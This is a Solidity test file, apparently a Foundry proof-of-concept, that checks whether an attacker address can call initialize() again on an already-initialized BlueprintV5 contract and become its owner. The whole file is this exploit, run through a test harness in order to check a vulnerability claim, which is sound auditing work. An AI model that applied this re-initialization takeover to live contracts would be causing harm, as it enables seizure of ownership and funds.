// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_230_L09_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBEEF);

        // BlueprintV5 was already initialized in setUp() by the deployer.
        // The claim asserts an attacker can re-initialize and take ownership.
        vm.prank(attacker);
        (bool ok, ) = address(blueprint).call(
            abi.encodeWithSelector(blueprint.initialize.selector)
        );

        // Harmful outcome: attacker re-initializes and becomes owner.
        assertTrue(ok, "attacker could not re-initialize");
        assertEq(blueprint.owner(), attacker, "attacker did not gain ownership");
    }
}
